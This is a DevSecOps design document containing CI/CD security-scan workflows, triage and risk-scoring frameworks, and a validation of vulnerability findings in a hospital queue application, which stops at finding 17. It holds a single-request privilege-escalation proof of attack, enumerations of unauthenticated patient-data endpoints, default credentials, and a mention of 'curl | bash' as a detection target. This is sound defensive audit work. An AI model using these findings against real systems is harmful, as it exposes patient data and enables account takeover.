# CI/CD

# **CI/CD & AI Risk Intelligence Integration**

The current CognitiveTrust architecture demonstrates a strong foundation in runtime configuration discovery and structured extraction. The Runtime Configuration Agent effectively identifies deployment-related artifacts and provides structured outputs for downstream processing.

However, the existing system operates primarily at an extraction and observation layer, lacking:

* Context-aware risk evaluation
* CI/CD pipeline intelligence
* Cross-domain correlation (config \+ code \+ pipeline)
* DevSecOps enforcement mechanisms

To evolve into a production-grade DevSecOps security platform, enhancements are required to introduce:

* CI/CD-aware security analysis
* Correlation across multiple security signals
* AI-driven risk decisioning
* Integration into developer workflows (PRs, pipelines)

## **Current Architecture (AS-IS)**

```
Meta Orchestrator
        ↓
Runtime Configuration Agent
        ↓
Architecture Agent
        ↓
Threat Modeler
        ↓
Output (Findings / Observations)
```

##

## **Key Gaps Identified**

1. ## **Lack of CI/CD Security Awareness**

Current state: CI/CD pipelines are treated as static configuration files

**Issues:**
CI/CD pipelines are:

* Execution engines
* Primary entry point for supply chain attacks

**Missing Capabilities:**
Detection of:

* Unsafe triggers (pull\_request\_target)
* Remote execution (curl | bash)
* Unpinned dependencies/actions
* Secret exposure in pipelines

2. ## **No Cross-Domain Correlation**

Current state: Each agent operates independently
Issue: Security risks emerge from combined conditions, not isolated findings
Example:

* Public exposure (config)
* Weak authentication (code)
* Unsafe deployment pipeline (CI/CD)

→ Combined risk is significantly higher, but currently undetected

3. ## **Absence of Risk Prioritization**

Current state: No severity or prioritization (by design)
Issue:
Outputs are informational, not actionable
No guidance on:

* What to fix first
* What is exploitable

# A.4

# **A.4 – CI/CD Integration: GitHub Actions Workflow for SAST**

**Objective**
Implement a Pull Request–triggered SAST workflow in GitHub Actions that:

* Runs automatically on every PR
* Detects code-level vulnerabilities
* Enforces security gates based on severity (HIGH/CRITICAL)
* Integrates results with CognitiveTrust platform for correlation and risk evaluation

**Architectural Alignment**
This workflow integrates into the enhanced CognitiveTrust pipeline as follows:

```
Developer PR
    ↓
GitHub Actions (SAST Workflow)
    ↓
SAST Tool Execution (Semgrep / CodeQL)
    ↓
Upload Results → CognitiveTrust API
    ↓
AI Risk Engine (Correlation + Context)
    ↓
Policy Engine Decision
    ↓
PR Status (PASS / BLOCK)
```

**Design Considerations**
**Security Goals**

* Detect vulnerabilities early in SDLC
* Prevent insecure code from merging
* Provide actionable feedback to developers

**Enforcement Strategy**

| Severity | Action |
| ----- | ----- |
| CRITICAL | Block PR |
| HIGH | Block PR |
| MEDIUM | Warn |
| LOW | Informational |

**Tooling Choice**

* **Semgrep** (fast, customizable)
* **GitHub CodeQL** (deep analysis)

**GitHub Actions Workflow (SAST)**
**YAML Configuration**

```
name: SAST Scan

on:
  pull_request:
    branches: [ "main", "develop" ]

permissions:
  contents: read
  security-events: write

jobs:
  sast:
    runs-on: ubuntu-latest

    steps:
      - name: Checkout Code
        uses: actions/checkout@v4

      # Run Semgrep SAST
      - name: Run SAST (Semgrep)
        uses: returntocorp/semgrep-action@v1
        with:
          config: "auto"
          generateSarif: "1"

      # Upload SARIF to GitHub Security tab
      - name: Upload SARIF Report
        uses: github/codeql-action/upload-sarif@v3
        with:
          sarif_file: semgrep.sarif

      # Upload results to CognitiveTrust
      - name: Send Results to CognitiveTrust
        run: |
          curl -X POST https://api.cognitivetrust.io/sast/upload \
          -H "Authorization: Bearer ${{ secrets.CT_API_KEY }}" \
          -F "file=@semgrep.sarif"

      # Enforce severity threshold
      - name: Enforce Security Gate
        run: |
          if grep -E '"severity": "(HIGH|CRITICAL)"' semgrep.sarif; then
            echo "❌ High/Critical vulnerabilities found. Blocking PR."
            exit 1
          else
            echo "✅ No blocking vulnerabilities found."
          fi
```

**Workflow Explanation**
Trigger

```
on:
  pull_request:
```

* Ensures scan runs on:
  * New PR
  * PR updates

Code Checkout

```
uses: actions/checkout@v4
```

Pulls latest PR code into runner

SAST Execution

```
uses: returntocorp/semgrep-action@v1
```

Runs static analysis
Detects:

* Injection flaws
* Insecure APIs
* Misconfigurations

Security Gate Enforcement

```
grep '"severity": "(HIGH|CRITICAL)"'
```

* If HIGH/CRITICAL found → ❌ Fail pipeline
* Blocks PR merge

# A.5

# **A.5 – CI/CD Integration: GitHub Actions Workflow for SCA**

**Objective**
Implement a Pull Request–triggered SCA workflow in GitHub Actions that:

* Runs automatically on every PR
* Identifies vulnerable dependencies (third-party libraries)
* Provides automated PR comments with vulnerability details
* Integrates results with CognitiveTrust for correlation and risk scoring

**Architectural Alignment**
This workflow aligns with the enhanced CognitiveTrust architecture:

```
Developer PR
    ↓
GitHub Actions (SCA Workflow)
    ↓
Dependency Scanner Execution
    ↓
Vulnerability Report (JSON/SARIF)
    ↓
Upload → CognitiveTrust Platform
    ↓
Correlation + AI Risk Engine
    ↓
PR Comments + Alerts
```

**Design Considerations**
**Security Goals**

* Detect vulnerable dependencies early
* Prevent introduction of exploitable libraries
* Provide developers with clear remediation guidance

**Enforcement Strategy**

| Severity | Action |
| ----- | ----- |
| CRITICAL | Block PR (optional) |
| HIGH | Warn \+ Comment |
| MEDIUM | Comment |
| LOW | Informational |

**Tooling Options**

* OWASP Dependency-Check (broad support)
* npm audit (Node.js)
* pip-audit (Python)

**GitHub Actions Workflow (SCA)**
**YAML Configuration**

```
name: SCA Scan

on:
  pull_request:
    branches: [ "main", "develop" ]

permissions:
  contents: read
  pull-requests: write

jobs:
  sca:
    runs-on: ubuntu-latest

    steps:
      - name: Checkout Code
        uses: actions/checkout@v4

      # Run OWASP Dependency Check
      - name: Run SCA (Dependency Check)
        uses: dependency-check/Dependency-Check_Action@main
        with:
          project: "MyApp"
          path: "."
          format: "JSON"
          out: "reports"

      # Upload report to CognitiveTrust
      - name: Send Results to CognitiveTrust
        run: |
          curl -X POST https://api.cognitivetrust.io/sca/upload \
          -H "Authorization: Bearer ${{ secrets.CT_API_KEY }}" \
          -F "file=@reports/dependency-check-report.json"

      # Extract vulnerabilities for PR comment
      - name: Parse Vulnerabilities
        run: |
          cat reports/dependency-check-report.json | jq '.dependencies[].vulnerabilities[] | {name, severity, description}' > vulns.json

      # Add PR Comment
      - name: Comment on PR
        uses: marocchino/sticky-pull-request-comment@v2
        with:
          path: vulns.json
```

**Workflow Explanation**
**Trigger**

```
on:
  pull_request:
```

Ensures scan runs on:

* New PR
* Code updates

**Dependency Scan Execution**

```
dependency-check/Dependency-Check_Action
```

Scans:

* package.json
* pom.xml
* requirements.txt

Identifies:

* CVEs
* Known vulnerable versions

# A.6

# **A.6 – CI/CD Integration: Nightly DAST Scans**

**Objective**
Implement a scheduled (nightly) DAST workflow that:

* Scans the staging environment for runtime vulnerabilities
* Runs automatically on a daily schedule
* Sends alerts to Slack on findings
* Integrates with CognitiveTrust for correlation and risk evaluation

**Architectural Alignment**
This workflow fits into the enhanced CognitiveTrust architecture:

```
Scheduler (GitHub Actions Cron)
        ↓
DAST Scan (Staging Environment)
        ↓
Vulnerability Report (HTML/JSON)
        ↓
Upload → CognitiveTrust Platform
        ↓
Correlation + AI Risk Engine
        ↓
Slack Alerts + Dashboard + Tickets
```

**Design Considerations**
**Security Goals**

* Identify runtime vulnerabilities not visible in SAST/SCA
* Validate application behavior in real environment
* Detect:
  * Injection flaws
  * Authentication issues
  * Misconfigurations
  * Exposed endpoints

**Scheduling Strategy**

| Frequency | Reason |
| ----- | ----- |
| Daily (Nightly) | Continuous monitoring |
| Off-peak hours | Avoid performance impact |

**Tooling**

* Owasp ZAP

**GitHub Actions Workflow (DAST)**

```
name: Nightly DAST Scan

on:
  schedule:
    - cron: "0 2 * * *"  # Runs daily at 2 AM UTC

jobs:
  dast:
    runs-on: ubuntu-latest

    steps:
      - name: Run DAST Scan (OWASP ZAP)
        uses: zaproxy/action-full-scan@v0.7.0
        with:
          target: "https://staging.example.com"
          cmd_options: "-a"

      - name: Upload DAST Report to CognitiveTrust
        run: |
          curl -X POST https://api.cognitivetrust.io/dast/upload \
          -H "Authorization: Bearer ${{ secrets.CT_API_KEY }}" \
          -F "file=@zap-report.html"

      - name: Send Slack Notification
        uses: slackapi/slack-github-action@v1.23.0
        with:
          payload: |
            {
              "text": "🚨 Nightly DAST Scan Completed. Check CognitiveTrust Dashboard for findings."}
```

**Workflow Explanation**

**Scheduled Trigger**

```
cron: "0 2 * * *"
```

* Executes daily at 2 AM UTC
* Ensures:
  * Continuous testing
  * Minimal impact on users

**DAST Execution**

```
zaproxy/action-full-scan
```

* Performs:
  * Spidering (endpoint discovery)
  * Active scanning
* Detects:
  * XSS
  * SQL Injection
  * Auth bypass
  * Security misconfigurations

# B.1

# **B.1 – Triage Decision Framework (TP / FP / AR)**

**Objective**
Define a standardized triage and validation framework to classify security findings into:

* True Positive (TP)
* False Positive (FP)
* Accepted Risk (AR)

This framework ensures:

* Consistent decision-making
* Reduced noise for developers
* Accurate prioritization for remediation
* Alignment with CognitiveTrust’s AI Risk Engine and DevSecOps workflows

**Scope**
This framework applies to findings from:

* SAST (code vulnerabilities)
* SCA (dependency vulnerabilities)
* DAST (runtime vulnerabilities)
* CI/CD security checks
* Runtime configuration analysis

**Classification Categories**

**True Positive (TP)**
A valid, exploitable vulnerability that exists in the system and requires remediation.

**Criteria:**

* Vulnerability is reproducible
* Exists in active code path / reachable component
* Exploitable under realistic conditions
* Impacts security (confidentiality, integrity, availability)

**False Positive (FP)**
A finding that is incorrect, non-exploitable, or not applicable.

**Criteria:**

* Not reproducible
* Occurs in dead code / unused component
* Tool misinterpretation
* Protected by existing controls

**Accepted Risk (AR)**
A valid vulnerability that is intentionally accepted due to business or technical constraints.

**Criteria:**

* Risk is known and documented
* Mitigating controls exist
* Fix is not feasible immediately
* Business justification approved

**Decision Tree (Triage Flow)**

```
START
  ↓
Is the finding reproducible?
  ↓
  NO → FALSE POSITIVE (FP)
  YES
  ↓
Is the vulnerable component reachable?
  ↓
  NO → FALSE POSITIVE (FP)
  YES
  ↓
Is exploitation realistically possible?
  ↓
  NO → ACCEPTED RISK (AR) or FP (based on context)
  YES
  ↓
Is there a business or technical reason to defer fix?
  ↓
  YES → ACCEPTED RISK (AR)
  NO → TRUE POSITIVE (TP)
```

**Validation Methodology**

**Step 1 – Reproducibility Check**

* Attempt to reproduce the issue:
  * Run exploit scenario
  * Validate input/output behavior

**Step 2 – Reachability Analysis**

* Check if:
  * Code is executed in runtime
  * Dependency is actually used
  * Endpoint is accessible

**Step 3 – Exploitability Assessment**

* Evaluate:
  * Required attacker access
  * Complexity of exploit
  * Preconditions

**Step 4 – Impact Analysis**

* Determine:
  * Data exposure
  * Privilege escalation
  * Service disruption

**Step 5 – Business Context Evaluation**

* Check:
  * Environment (dev vs production)
  * Asset criticality
  * Compensating controls

**Examples**

**SAST Example \- SQL Injection in API**

* Input directly concatenated
* Endpoint publicly accessible

✅ Classification: True Positive (TP)

**SCA Example \- Vulnerable library (lodash)**

* Version vulnerable
* Function not used in code

❌ Classification: **False Positive (FP)**

**DAST Example \- XSS in staging environment**

* Valid vulnerability
* Only accessible internally

⚠️ Classification: **Accepted Risk (AR)**

**CI/CD Example \- CI/CD Example**

* Valid risk
* Only used in internal pipeline
* Low impact

⚠️ Classification: **Accepted Risk (AR)**

**Triage Matrix**

| Criteria | TP | FP | AR |
| ----- | ----- | ----- | ----- |
| **Reproducible** | **Yes** | **No** | **Yes** |
| **Reachable** | **Yes** | **No** | **Yes** |
| **Exploitable** | **Yes** | **No** | **Limited** |
| **Business Acceptance** | **No** | **N/A** | **Yes** |

**Integration with CognitiveTrust Architecture**

**Flow Integration**

```
Findings (SAST/SCA/DAST/CI-CD)
        ↓
Triage Engine (TP/FP/AR Classification)
        ↓
AI Risk Engine
        ↓
Policy Engine
        ↓
Actions:
  - Fix Required (TP)
  - Ignore (FP)
  - Monitor (AR)
```

**AI-Assisted Triage**

CognitiveTrust can enhance triage by:

* Auto-classifying findings
* Suggesting TP/FP/AR labels
* Providing reasoning:
  * “Not reachable in runtime → FP”
  * “Used in auth module → TP”

# B.2

# **B.2 – Triage Decision Tree (TP / FP / AR)**

**Objective**
Create a visual decision tree to standardize triage of security findings into:

* True Positive (TP)
* False Positive (FP)
* Accepted Risk (AR)

This ensures:

* Consistency across teams
* Faster triage decisions
* Easy integration into CognitiveTrust workflows

**Decision Logic**
The decision flow is based on:

* Environment Context
* Reachability
* Exploitability
* Mitigations
* Business Decision

**Core Questions**

* Is the code deployed in production?
* Is the vulnerable component reachable?
* Is input user-controlled?
* Are mitigating controls present?
* Is the risk accepted?

**Mermaid Decision Tree**

```
flowchart TD

A[Start: Security Finding] --> B{Is code in production?}

B -->|No| FP1[False Positive OR Accepted Risk<br>Reason: Not deployed]
B -->|Yes| C{Is component reachable?}

C -->|No| FP2[False Positive<br>Reason: Dead code / unused path]
C -->|Yes| D{Is input user-controlled?}

D -->|No| E{Is there any exploit path?}

E -->|No| FP3[False Positive<br>Reason: Not exploitable]
E -->|Yes| F{Are mitigating controls present?}

D -->|Yes| F{Are mitigating controls present?}

F -->|Yes| G{Are controls effective?}

G -->|Yes| AR1[Accepted Risk<br>Reason: Mitigated]
G -->|No| H{Business acceptance?}

F -->|No| H{Business acceptance?}

H -->|Yes| AR2[Accepted Risk<br>Document + Monitor]
H -->|No| TP[True Positive<br>Fix Required]


```

# C.1

# **C.1 – Triage Attribute Framework (Weighted Risk Scoring Model)**

**Objective**
Define a standardized triage attribute framework to evaluate and prioritize security findings using a weighted scoring model.

This framework enables:

* Consistent risk prioritization
* AI-driven decision making within CognitiveTrust
* Context-aware triage beyond simple severity
* Integration with TP/FP/AR classification and CI/CD enforcement

**Overview**
Each finding is evaluated across 6 core attributes, with assigned weights contributing to a final risk score (0–10).

**Final Risk Score Formula**
Document: Exploitability (30%), Impact (25%), Business Context (20%), Compensating Controls (10%), Patch Availability (10%), Threat Intel (5%)

Risk=0.30E+0.25I+0.20B+0.10C+0.10P+0.05T

E \= Exploitability
I \= Impact
B \= Business Context
C \= Compensating Controls
P \= Patch Availability
T \= Threat Intelligence

**Attribute Definitions**

**Exploitability (Weight: 30%)**
Measures how easily an attacker can exploit the vulnerability.

| Score | Description |
| ----- | ----- |
| 0–2 | Very hard to exploit |
| 3–5 | Requires specific conditions |
| 6–8 | Exploitable with moderate effort |
| 9–10 | Easily exploitable (public exploit available) |

Key Factors:

* Attack complexity
* Required access level
* Availability of exploit tools

**Impact (Weight: 25%)**
Measures the potential damage if exploited.

| Score | Impact |
| ----- | ----- |
| 0–2 | Minimal impact |
| 3–5 | Limited data exposure |
| 6–8 | Significant data/system impact |
| 9–10 | Critical (full compromise, RCE) |

Key Factors:

* Data sensitivity
* Privilege escalation
* Service disruption

**Business Context (Weight: 20%)**
Evaluates importance of affected asset in business operations.

| Score | Context |
| ----- | ----- |
| 0–2 | Non-critical system |
| 3–5 | Internal tool |
| 6–8 | Customer-facing system |
| 9–10 | Revenue-critical / production |

Key Factors:

* Environment (prod vs dev)
* User exposure
* Business dependency

**Compensating Controls (Weight: 10%)**
Measures effectiveness of existing security controls.

| Score | Control Strength |
| ----- | ----- |
| 0–2 | Strong controls in place |
| 3–5 | Partial mitigation |
| 6–8 | Weak controls |
| 9–10 | No controls |

Examples:

* WAF
* Input validation
* Authentication layers

**Patch Availability (Weight: 10%)**
Evaluates ease of remediation.

| Score | Patch Status |
| ----- | ----- |
| 0–2 | Patch readily available |
| 3–5 | Patch exists but complex |
| 6–8 | No official patch |
| 9–10 | Unknown or difficult fix |

**Threat Intelligence (Weight: 5%)**
Incorporates real-world threat data.

| Score | Threat Context |
| ----- | ----- |
| 0–2 | No known exploitation |
| 3–5 | Theoretical risk |
| 6–8 | Observed in limited attacks |
| 9–10 | Actively exploited in wild |

Sources:

* CVE feeds
* Exploit DB

**Scoring Example \- SQL Injection in production API**

| Attribute | Score | Weight | Contribution |
| ----- | ----- | ----- | ----- |
| Exploitability | 9 | 30% | 2.7 |
| Impact | 9 | 25% | 2.25 |
| Business Context | 8 | 20% | 1.6 |
| Controls | 7 | 10% | 0.7 |
| Patch | 2 | 10% | 0.2 |
| Threat Intel | 8 | 5% | 0.4 |

Risk Score \= 7.85 / 10

Decision

* Classification: True Positive
* Action: Immediate Fix Required

**Risk Level Mapping**

| Score Range | Risk Level | Action |
| ----- | ----- | ----- |
| 0 – 2.9 | Low | Monitor |
| 3 – 5.9 | Medium | Fix in backlog |
| 6 – 7.9 | High | Priority fix |
| 8 – 10 | Critical | Immediate action / block |

# B.3

**Summary Table**

| \# | Finding | Severity | Classification | Confidence |
| ----- | :---- | :---- | :---- | :---- |
| 1 | Hardcoded JWT Secret Key | Critical | ✅ True Positive | High |
| 2 | Missing HTTPS/TLS Encryption | Critical | ✅ True Positive | High |
| 3 | User Role Manipulation via Registration | Critical | ✅ True Positive | High |
| 4 | Default Credentials in Seed Data | High | ✅ True Positive | High |
| 5 | IDOR in Doctor Queue and Appointment Access | High | ✅ True Positive | High |
| 6 | JWT Token Stored in localStorage | High | ✅ True Positive | High |
| 7 | Missing Authorization on Cancel Appointment | High | ✅ True Positive | High |
| 8 | Missing Rate Limiting on Authentication Endpoints | High | ✅ True Positive | High |
| 9 | No Database Encryption at Rest | High | ⚠️ True Positive (Severity Overstated) | Medium |
| 10 | Overly Permissive CORS Policy | High | ⚠️ Partial True Positive | Medium |
| 11 | WebSocket Connection Without Authentication | High | ✅ True Positive | High |
| 12 | Excessive JWT Token Expiration Time | Medium | ✅ True Positive | High |
| 13 | Hardcoded Database Connection String | Medium | ⚠️ Partial False Positive | Medium |
| 14 | Missing Authorization on Doctor Schedule Modification | Medium | ✅ True Positive | High |
| 15 | Missing Security Headers | Medium | ✅ True Positive | High |
| 16 | Password Hash Exposure in Database | Medium | ❌ False Positive | High |
| 17 | Race Condition in Queue Position Assignment | Medium | ✅ True Positive | Medium |
| 18 | TOCTOU in Appointment Creation | Medium | ✅ True Positive | High |
| 19 | Unrestricted User Enumeration via Admin Endpoint | Medium | ⚠️ Partial False Positive | Medium |
| 20 | Admin Dashboard Statistics Accessible to Any Admin | Low | ❌ False Positive | High |
| 21 | Concurrent WebSocket Broadcast Race Condition | Low | ✅ True Positive | Medium |
| 22 | Missing CSRF Protection on State-Changing Operations | Low | ❌ False Positive | High |

**Counts:** 16 True Positives | 3 False Positives | 3 Partial / Severity-Adjusted

# **Detailed Analysis**

## **1\. Hardcoded JWT Secret Key**

**Severity:** Critical | **Classification:** ✅ True Positive
Code Evidence (backend/auth.py, Line 12):

```
SECRET_KEY = "hospital-queue-secret-key-change-in-production"
```

**Reason:** Confirmed in the actual codebase. The secret is a weak, predictable string hardcoded directly in source. It is used on line 31 (jwt.encode) and line 44 (jwt.decode). If the repository is public or the code is leaked (e.g., via a Docker image), any attacker can forge valid JWT tokens for any user ID, including admin. The ACCESS\_TOKEN\_EXPIRE\_MINUTES \= 480 combined with no token revocation makes this catastrophic — forged tokens are valid for 8 hours each.

**Risk Factors:**

* Secret is committed to version control
* Predictable / dictionary-like value
* No environment variable fallback
* GitHub repository name visible in report metadata

## **2\. Missing HTTPS/TLS Encryption**

Severity: Critical | Classification: ✅ True Positive
Code Evidence (frontend/nginx.conf, Line 2; docker-compose.yml, Lines 13–14):

```
listen 80;
---
ports:
  - "80:80"
```

**Reason:** nginx.conf only configures an HTTP listener on port 80\. No listen 443 ssl directive exists, no SSL certificate configuration, and docker-compose.yml only maps 80:80. All traffic — including JWT tokens, login credentials, patient names, and medical notes — transmits in plaintext. This is a HIPAA violation and trivially exploitable via man-in-the-middle on any shared network.

## **3\. User Role Manipulation via Registration**

Severity: Critical | Classification: ✅ True Positive
Code Evidence (backend/routes/auth\_routes.py, Line 22; backend/schemas.py, Line 12):

```
# schemas.py
class UserCreate(BaseModel):
    role: str = "patient"   # No enum constraint, any value accepted

# auth_routes.py
role=UserRole(payload.role),  # Directly uses user-supplied value
```

**Reason:** The UserCreate schema accepts role as a free-form str with a default of "patient", but nothing prevents a user from sending "admin" or "doctor". The route blindly passes payload.role to UserRole(...) without any validation or restriction. A single HTTP request to POST /api/auth/register with {"role": "admin"} creates a fully privileged admin account, bypassing all access controls. This is the most critical vulnerability in the entire application.

**Proof of Attack:**

```
POST /api/auth/register
{"email":"attacker@x.com","password":"any","full_name":"Hacker","role":"admin"}
→ Returns valid admin JWT token immediately
```

## **4\. Default Credentials in Seed Data**

Severity: High | Classification: ✅ True Positive

**Reason:** backend/seed.py creates well-known accounts (admin@hospital.com / admin123, multiple doctors with doctor123, patients with patient123). These credentials are printed to stdout during seeding. While seed scripts are intended for development, there is no environment guard preventing them from being run in production. Given the repository structure creates these on startup or during deployment, these credentials are effectively known to anyone with access to the source code. Combined with no rate limiting on login (Finding \#8), brute-forcing is trivial.

## **5\. IDOR in Doctor Queue and Appointment Access**

Severity: High | Classification: ✅ True Positive
Code Evidence (backend/routes/doctor\_routes.py, Lines 38–64 and 67–88):

```
@router.get("/{doctor_id}/queue", response_model=List[AppointmentOut])
def doctor_queue(doctor_id: int, db: Session = Depends(get_db)):
    # No authentication dependency — no get_current_user or require_role
...

@router.get("/{doctor_id}/appointments/today", response_model=List[AppointmentOut])
def doctor_today(doctor_id: int, db: Session = Depends(get_db)):
    # Same — no authentication
```

**Reason:** Both endpoints have zero authentication. The only dependency is get\_db. An unauthenticated attacker can enumerate all doctor IDs (integers starting from 1\) and collect all patient names, priorities (including EMERGENCY/URGENT), appointment times, and appointment IDs. This is a clear IDOR and a serious HIPAA/GDPR violation. Compare with list\_doctors and get\_doctor which are also unauthenticated — this may be intentional for public doctor listing, but the queue and patient data must be protected.

## **6\. JWT Token Stored in localStorage**

Severity: High | Classification: ✅ True Positive
Code Evidence (frontend/src/context/AuthContext.jsx, Lines 20–21; frontend/src/services/api.js, Line 6):

**Reason:** Storing JWT tokens in localStorage is a well-established security anti-pattern. Any JavaScript running on the page — whether injected via XSS, a compromised npm dependency, or a browser extension — can call localStorage.getItem('token') and exfiltrate the token. Given the 480-minute expiry and lack of server-side token revocation (logout is client-side only), a stolen token gives 8 hours of unauthorized access with no way to invalidate it.

## **7\. Missing Authorization on Cancel Appointment**

Severity: High | Classification: ✅ True Positive
Code Evidence (backend/routes/appointment\_routes.py, Lines 133–147):

```
@router.post("/{appt_id}/cancel", response_model=AppointmentOut)
async def cancel(appt_id: int, db: Session = Depends(get_db), current_user: User = Depends(get_current_user)):
    appt = db.query(Appointment).filter(Appointment.id == appt_id).first()
    if not appt:
        raise HTTPException(404, "Appointment not found")
    # ❌ NO ownership check — any authenticated user can cancel any appointment
    appt.status = AppointmentStatus.CANCELLED
```

**Reason:** The \`cancel\` endpoint authenticates the user (via \`get\_current\_user\`) but never checks if \`appt.patient\_id \== current\_user.id\`. Contrast this with \`check\_in\` on line 122 which correctly checks \`if appt.patient\_id \!= current\_user.id and current\_user.role \== UserRole.PATIENT: raise HTTPException(403, ...)\`. Any patient can cancel any other patient's appointment. This is a clear ownership bypass / IDOR.

## **8\. Missing Rate Limiting on Authentication Endpoints**

Severity: High | Classification: ✅ True Positive
Code Evidence (backend/main.py, backend/routes/auth\_routes.py):

```
# main.py — No rate limiting middleware
# auth_routes.py — No @limiter.limit decorator on /register or /login
```

Reason: Neither main.py nor the auth routes import or use any rate limiting library (e.g., slowapi, fastapi-limiter). The login endpoint at /api/auth/login (line 36\) and the register endpoint (line 12\) accept unlimited requests per IP. Combined with:

* Known default passwords from seed.py
* Sequential integer user IDs
* Identical error messages possible for user enumeration

This enables automated credential stuffing and brute-force attacks.

## **9\. No Database Encryption at Rest**

Severity: High | Classification: ⚠️ True Positive (Severity Overstated)
Code Evidence (backend/database.py, Line 4; docker-compose.yml, Lines 6–7):

```
DATABASE_URL = "sqlite:///./hospital.db"
...
volumes:
  - db_data:/app
```

**Reason:** Confirmed — SQLite database is unencrypted and mounted via Docker volume, making hospital.db directly accessible if the host or container is compromised. This is a genuine vulnerability for a healthcare application storing PII and medical records.

**Why Severity Is Overstated:** Standard SQLCipher integration with SQLAlchemy is non-trivial and the actual risk requires container or host-level access first. The severity rating of "High" is defensible, but this is a defense-in-depth measure, not a direct attack vector. The finding is real but the impact description is realistic only as a secondary exploitation step.

## **10\. Overly Permissive CORS Policy**

Severity: High | Classification: ⚠️ Partial True Positive
Code Evidence (backend/main.py, Lines 15–21):

```
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)
```

**Why It's a True Positive:** The combination of allow\_origins=\["\*"\] with allow\_credentials=True is explicitly forbidden by the CORS spec — browsers will reject such requests. This is a misconfiguration that will cause issues. In practice, browsers refuse credentialed cross-origin requests when allow\_origins is "\*".

**Why It's Partially Overstated:** Since the application uses \`Authorization: Bearer \<token\>\` headers (not cookies), CSRF attacks requiring automatic credential sending do not apply — browsers don't automatically attach \`Authorization\` headers cross-origin. The actual attack surface is narrower than described. The CORS configuration is still wrong and should be fixed, but the stated attack path (malicious site making credentialed requests) is partially mitigated by the header-based auth.

## **11\. WebSocket Connection Without Authentication**

Severity: High | Classification: ✅ True Positive
Code Evidence (backend/routes/queue\_routes.py, Lines 8–16):

```
@router.websocket("/ws/queue/{doctor_id}")
async def queue_websocket(websocket: WebSocket, doctor_id: int):
    channel = f"doctor_{doctor_id}"
    await manager.connect(websocket, channel)  # No token check whatsoever
```

**Reason:** The WebSocket handler accepts any connection without any authentication or authorization. Broadcasts from \_recalculate\_queue() send patient names, priorities (EMERGENCY/URGENT/NORMAL), appointment IDs, and queue positions to all subscribers. Any unauthenticated client can connect to ws://host/ws/queue/1, /ws/queue/2, etc., and passively receive a live stream of patient activity. This is a concrete HIPAA violation.

## **12\. Excessive JWT Token Expiration Time**

Severity: Medium | Classification: ✅ True Positive
Code Evidence (backend/auth.py, Line 14):

```
ACCESS_TOKEN_EXPIRE_MINUTES = 480  # 8 hours
```

Reason: 480 minutes (8 hours) is excessive for a medical application. There is no server-side token revocation mechanism — once a token is issued, it cannot be invalidated before expiry. This means:

* A logout only removes the token client-side; the token remains valid on the server
* Stolen tokens (via XSS, network sniffing, device theft) persist for 8 hours
* The standard for healthcare applications is 15–30 minutes for access tokens with refresh token rotation

## **13\. Hardcoded Database Connection String**

Severity: Medium | Classification: ⚠️ Partial False Positive
Code Evidence (backend/database.py, Line 4):

```
DATABASE_URL = "sqlite:///./hospital.db"
```

**Why It's Partially False Positive:** The report claims "docker-compose.yml line 9 sets DATABASE\_URL env var, the code doesn't read from environment, making it ineffective." This is correct — database.py does not use os.getenv(). However, the vulnerability framing is misleading:

* The hardcoded value is SQLite — there are no credentials embedded in the connection string
* The only "secret" disclosed is the filename (hospital.db) which is benign information
* The real issue here is operational inflexibility and failure to honor the Docker environment variable — but this is a configuration/DevOps concern, not a security vulnerability in the traditional sense

The finding is partially valid (the env var override doesn't work), but it is not meaningfully exploitable on its own. It should be rated Informational or Low, not Medium.

## **14\. Missing Authorization on Doctor Schedule Modification**

Severity: Medium | Classification: ✅ True Positive
Code Evidence (backend/routes/doctor\_routes.py, Lines 91–107 and 110–122):

```
@router.post("/{doctor_id}/schedule")
def set_schedule(doctor_id: int, ..., current_user: User = Depends(require_role("doctor", "admin"))):
    # ✅ Checks role is doctor or admin
    # ❌ Does NOT check: doctor.user_id == current_user.id
    db.query(DoctorSchedule).filter(DoctorSchedule.doctor_id == doctor_id).delete()
```

**Reason:** The require\_role("doctor", "admin") check confirms the user is a doctor, but anyone with the doctor role can modify any other doctor's schedule by providing a different doctor\_id in the URL. The update\_consultation\_time endpoint has the same flaw. A malicious doctor could set a competitor's schedule to unavailable, manipulate queue calculation, or cause schedule corruption.

## **15\. Missing Security Headers**

Severity: Medium | Classification: ✅ True Positive
Code Evidence (frontend/nginx.conf):

```
server {
    listen 80;
    # No add_header Content-Security-Policy
    # No add_header X-Frame-Options
    # No add_header X-Content-Type-Options
    # No add_header Strict-Transport-Security
    # No add_header Referrer-Policy
}
```

**Reason:** The nginx configuration contains no security headers at all. The absence of:

* CSP: Allows inline scripts and unrestricted resource loading → increases XSS severity
* X-Frame-Options / frame-ancestors CSP: Allows the app to be embedded in iframes → clickjacking
* X-Content-Type-Options: Allows MIME-type sniffing
* HSTS: No enforcement of HTTPS even if configured later
* Referrer-Policy: Leaks full URL in referrer headers

All of these are confirmed absent from the nginx.conf file.

## **16\. Password Hash Exposure in Database**

Severity: Medium | Classification: ❌ False Positive
Code Evidence (backend/auth.py, Lines 16, 20–21):

```
pwd_context = CryptContext(schemes=["bcrypt"], deprecated="auto")

def hash_password(password: str) -> str:
    return pwd_context.hash(password)
```

Why It's a False Positive: The report conflates two separate concerns:

* Bcrypt is a strong algorithm — bcrypt with default cost factor (\~12 rounds) is specifically designed to be slow for offline cracking. It is the industry standard for password hashing in Python applications.
* The "vulnerability" is actually the seed data problem (Finding \#4) — the report's attack path depends entirely on knowing that the hashed passwords correspond to admin123, doctor123, and patient123. This is already covered as Finding \#4 (Default Credentials).

Storing bcrypt hashes in a database is correct and expected behavior. There is no vulnerability in using bcrypt. The finding should not exist independently — it is a duplicate/extension of Finding \#4 and the "No Database Encryption" finding (\#9). Rating this as a separate Medium vulnerability is incorrect.

## **17\. Race Condition in Queue Position Assignment**

Severity: Medium | Classification: ✅ True Positive
Code Evidence (backend/routes/appointment\_routes.py, Lines 26–64):=

```
async def _recalculate_queue(doctor_id: int, db: Session):
    waiting = db.query(Appointment).filter(...).all()  # Read
    # ... sort and assign positions ...
    for pos, appt in enumerate(ordered, 1):
        appt.queue_position = pos                      # Modify
    db.commit()                                         # Write — No locks held

```

**Reason:** The queue recalculation function has a classic read-modify-write race condition. SQLite's default isolation level provides some protection, but under concurrent load:

* Two simultaneous check-ins trigger two \_recalculate\_queue calls
* Both read identical appointment state
* Both compute and assign queue positions independently
* The last commit wins, potentially overwriting the other's changes with stale data

